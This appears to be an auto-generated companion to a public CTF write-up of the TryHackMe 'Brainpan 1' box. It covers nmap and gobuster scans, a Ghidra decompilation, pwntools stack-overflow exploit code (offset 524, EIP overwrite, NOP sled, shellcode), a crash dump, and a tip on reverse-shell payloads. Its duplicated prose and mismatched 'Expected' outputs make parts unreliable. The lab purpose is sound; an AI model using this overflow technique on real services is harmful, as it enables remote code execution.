# Reconnaissance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACE21BBCF42882BE`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/Brainpan 1/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Brainpan%201/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** TryHackMe
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} Port 10000 is hosting a website running from SimpleHTTP/0.6 Python/2.7.3 that displays a security graphic

## Concept

nmap -sC -sV {target_ip} Port 10000 is hosting a website running from SimpleHTTP/0.6 Python/2.7.3 that displays a security graphic

## Objective

Reproduce the documented solution for Reconnaissance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- gobuster
- Ghidra
- Writing the exploit

## Tools

nmap, gobuster, netcat, python, pwntools, strings, file, ghidra

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} Port 10000 is hosting a website running from SimpleHTTP/0.6 Python/2.7.3 that displays a security graphic

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2022-12-28 02:43 EST
Nmap scan report for {target_ip}
Host is up (0.13s latency).
Not shown: 998 closed ports
PORT      STATE SERVICE VERSION
9999/tcp  open  abyss?
| fingerprint-strings: 
|   NULL: 
|     _| _| 
|     _|_|_| _| _|_| _|_|_| _|_|_| _|_|_| _|_|_| _|_|_| 
|     _|_| _| _| _| _| _| _| _| _| _| _| _|
|     _|_|_| _| _|_|_| _| _| _| _|_|_| _|_|_| _| _|
|     [________________________ WELCOME TO BRAINPAN _________________________]
|_    ENTER THE PASSWORD
10000/tcp open  http    SimpleHTTPServer 0.6 (Python 2.7.3)
|_http-server-header: SimpleHTTP/0.6 Python/2.7.3
|_http-title: Site doesn't have a title (text/html).
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port9999-TCP:V=7.80%I=7%D=12/28%Time=63ABF3C7%P=x86_64-pc-linux-gnu%r(N
SF:ULL,298,"_\|\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF

### analysis: gobuster

gobuster dir -u http://{target_ip}:10000/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt -t 50

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}:10000/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.3
[+] Extensions:              html,txt
[+] Timeout:                 10s
===============================================================
2022/12/28 03:25:30 Starting gobuster in directory enumeration mode
===============================================================
/index.html           (Status: 200) [Size: 215]
/bin                  (Status: 301) [Size: 0] [--> /bin/]
===============================================================
2022/12/28 04:21:28 Finished
==============================================

### analysis: Ghidra

We can analyze the binary in Ghidra and look at the decompilation for the main function A very rough markup of the program can be seen here:

```c
int __cdecl _main(int _Argc,char **_Argv,char **_Env)

{
  int iVar1;
  size_t LENGTH_OF_USER_INPUT;
  size_t in_stack_fffff9f0;
  sockaddr SOCKET_ADDRESS;
  undefined local_5cc [4];
  undefined4 local_5c8;
  SOCKET SOCKET;
  SOCKET SOCKET_ID;
  WSADATA winSocketData;
  undefined4 local_414;
  undefined4 LISTENING_PORT;
  int SOCKET_ADDRESS_LENGTH;
  char *ACCESS_GRANTED_STRING;
  char *ACCESS_DENIED_STRING;
  char *USER_INPUT;
  char CLEARED_MEMORY [1016];
  
  __alloca(in_stack_fffff9f0);
  ___main();
  USER_INPUT = 
  "_|                            _|                                        \n_|_|_|    _|  _|_|    _ |_|_|      _|_|_|    _|_|_|      _|_|_|  _|_|_|  \n_|    _|  _|_|      _|    _|  _|  _|    _|  _|     _|  _|    _|  _|    _|\n_|    _|  _|        _|    _|  _|  _|    _|  _|    _|  _|    _|  _|    _ |\n_|_|_|    _|          _|_|_|  _|  _|    _|  _|_|_|      _|_|_|  _|    _|\n                                             _|                          \n                                            _ |\n\n[________________________ WELCOME TO BRAINPAN _________________________]\n                           ENTER THE PASSWORD                              \n\n                          >> "
  ;
  ACCESS_DENIED_STRING = "                          ACCESS DENIED\n";
  ACCESS_GRANTED_STRING = "                          ACCESS GRANTED\n";
  LISTENING_PORT = 9999;
  local_414 = 1;
  _printf("[+] initializing winsock...");
                    /* 514 is the wVersionRequested for the winsock api */
  iVar1 = _WSAStartup@8(514,&winSocketData);
  if (iVar1 == 0) {
    _printf("done.\n");
    iVar1 = 1;
    SOCKET_ID = _socket@12(2,1,0);
    if (SOCKET_ID == 0xffffffff) {
      iVar1 = _WSAGetLastError@0();
      _printf("[!] could not create socket: %d",iVar1);
    }
    _printf("[+] server socket created.\n",iVar1);
    local_5cc._0_2_ = 2;
    local_5c8 = 0;
    local_5cc._2_2_ = _htons@4(9999);
    iVar1 = _bind@12(SOCKET_ID,(sockaddr *)local_5cc,0x10);
    if (iVar1 == -1) {
      iVar1 = _WSAGetLastError@0();
      _printf("[!] bind failed: %d",iVar1);
    }
    _printf("[+] bind done on port %d\n",LISTENING_PORT);
    _listen@8(SOCKET_ID,3);
    _printf("[+] waiting for connections.\n");
    SOCKET_ADDRESS_LENGTH = 0x10;
    while (SOCKET = _accept@12(SOCKET_ID,&SOCKET_ADDRESS,&SOCKET_ADDRESS_LENGTH),
          SOCKET != 0xffffffff) {
      _printf("[+] received connection.\n");
      _memset(CLEARED_MEMORY,0,1000);
      LENGTH_OF_USER_INPUT = _strlen(USER_INPUT);
      _send@16(SOCKET,USER_INPUT,LENGTH_OF_USER_INPUT,0);
      _recv@16(SOCKET,CLEARED_MEMORY,1000,0);
      local_414 = _get_reply(CLEARED_MEMORY);
      _printf("[+] check is %d\n",local_414);
      iVar1 = _get_reply(CLEARED_MEMORY);
      if (iVar1 == 0) {
        LENGTH_OF_USER_INPUT = _strlen(ACCESS_DENIED_STRING);
        _send@16(SOCKET,ACCESS_GRANTED_STRING,LENGTH_OF_USER_INPUT,0);
      }
      else {
        LENGTH_OF_USER_INPUT = _strlen(ACCESS_GRANTED_STRING);
        _send@16(SOCKET,ACCESS_DENIED_STRING,LENGTH_OF_USER_INPUT,0);
      }
      _closesocket@4(SOCKET);
    }
    iVar1 = _WSAGetLastError@0();
    _printf("[!] accept failed: %d",iVar1);
  }
  else {
    iVar1 = _WSAGetLastError@0();
    _printf("[!] winsock init failed: %d",iVar1);
  }
  return 1;
}
```

### exploitation: Writing the exploit

There is a buffer overflow as a result of calling _recv with a 1000-byte input. I wrote a simple exploit using pwntools that connected to a version of the service that I ran locally using wine64 brainpan.exe The binary provides an error message: "Unhandled page fault on read access to at address " After fuzzing for a bit, I found that the offset of 524 allows us to control the read address: This code provides the following error: wine: Unhandled page fault on read access to DEADBEEF at address D

```python3
#!/bin/python3

from pwn import *

context.log_level = 'debug'

r = remote('localhost', 9999)

offset = 524
payload = b'A'*offset
payload += p32(0xdeadbeef)

r.sendline(payload)

r.interactive()
```

**Expected:** brainpan.exe: +CHECKSUM !DATA-EXEC-PREVENT !RUNS-IN-APP-CONTAINER +CONSIDER-MANIFEST !VERI

### exploitation: Writing the exploit (command 2)

There is a buffer overflow as a result of calling _recv with a 1000-byte input. I wrote a simple exploit using pwntools that connected to a version of the service that I ran locally using wine64 brainpan.exe The binary provides an error message: "Unhandled page fault on read access to at address " After fuzzing for a bit, I found that the offset of 524 allows us to control the read address: This code provides the following error: wine: Unhandled page fault on read access to DEADBEEF at address D

Documented artifact:
Wine-dbg>c
Unhandled exception: page fault on read access to 0xdeadbeef in 32-bit code (0x00000000deadbeef).
Register dump:
 CS:0023 SS:002b DS:002b ES:002b FS:006b GS:0063
 EIP:deadbeef ESP:0042f870 EBP:41414141 EFLAGS:00010297(  R- --  I S -A-P-C)
 EAX:ffffffff EBX:3116f000 ECX:0042f660 EDX:ffffffff
 ESI:00000000 EDI:00000000
Stack dump:
0x000000000042f870:  0042fa900042000a 00000000000003e8
0x000000000042f880:  0000000000000000 0042f92000000000
0x000000000042f890:  0000000000000000 0000001000000000
0x000000000042f8a0:  000000007bcd1f50 0042f90800000000
0x000000000042f8b0:  0100007f5ea10002 0000000000000000
0x000000000042f8c0:  000000000f270002 00000000ffffffff
0x000000000042f8d0:  0042fa100042f8f0 0000002400000028
0x000000000042f8e0:  536e695702020202 00302e32206b636f
0x000000000042f8f0:  7bc5c4167fa14438 7bc5cbe50042f9f8
0x000000000042f900:  0042fb700042f920 7bc520ba0042fa78
0x000000000042f910:  0000000000000000 b4cb650000000000
0x000000000042f920:  000000020

**Expected:** brainpan.exe: +CHECKSUM !DATA-EXEC-PREVENT !RUNS-IN-APP-CONTAINER +CONSIDER-MANIFEST !VERI

### exploitation: Writing the exploit (command 3)

There is a buffer overflow as a result of calling _recv with a 1000-byte input. I wrote a simple exploit using pwntools that connected to a version of the service that I ran locally using wine64 brainpan.exe The binary provides an error message: "Unhandled page fault on read access to at address " After fuzzing for a bit, I found that the offset of 524 allows us to control the read address: This code provides the following error: wine: Unhandled page fault on read access to DEADBEEF at address D

```python3
offset = 524
payload = b'A'*offset
payload += p32(0x311712f3)
payload += b'\x90'*32
payload += shellcode
```

**Expected:** brainpan.exe: +CHECKSUM !DATA-EXEC-PREVENT !RUNS-IN-APP-CONTAINER +CONSIDER-MANIFEST !VERI

## Lessons Learned

- The linux/x86/shell_reverse_tcp and windows/shell_reverse_tcp payloads may work much better than the linux/x86/shell/reverse_tcp and windows/shell/reverse_tcp payloads Basically, try different payloads

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/Brainpan 1/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Brainpan%201/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
